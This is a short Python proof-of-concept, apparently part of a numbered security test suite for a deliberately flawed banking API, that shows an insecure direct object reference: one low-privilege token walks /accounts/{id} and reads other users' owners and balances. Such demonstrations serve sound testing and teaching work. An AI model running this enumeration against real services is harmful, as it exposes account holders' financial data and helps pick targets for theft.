#!/usr/bin/env python3
"""FLAW: GET /accounts/{id} authenticates the caller but never checks ownership, letting
any user enumerate every account id, owner and balance in the bank to pick targets."""
from _common import banner, register, balance, verdict, BASE
import httpx

banner("06 - Unauthorized account read / full ledger enumeration",
       "get_account() takes Depends(current_user) but never compares row['owner_id'] to user")

attacker, atk_h = register("attacker")
victims = [register("victim")[0] for _ in range(3)]
print(f"\n  attacker owns only account {attacker}")
print(f"  three unrelated accounts exist: {victims}")

print("\n  walking /accounts/{id} with the attacker's token:")
seen = []
for aid in range(1, max(victims) + 1):
    r = httpx.get(f"{BASE}/accounts/{aid}", headers=atk_h, timeout=30)
    if r.status_code == 200:
        row = r.json()
        seen.append(row)
        if row["id"] in victims or row["id"] == attacker:
            mark = "  <- ours" if row["id"] == attacker else "  <- someone else's"
            print(f"    account {row['id']:>3}  owner {row['owner_id']:>3}  balance {row['balance']}{mark}")

foreign = [r for r in seen if r["owner_id"] != attacker]
print(f"\n  read {len(seen)} accounts, {len(foreign)} of which belong to other users")

verdict(len(foreign) > 0,
        f"enumerated {len(seen)} accounts and {len(foreign)} foreign balances with one "
        f"low-privilege token - the target selection step for exploits 01-05")
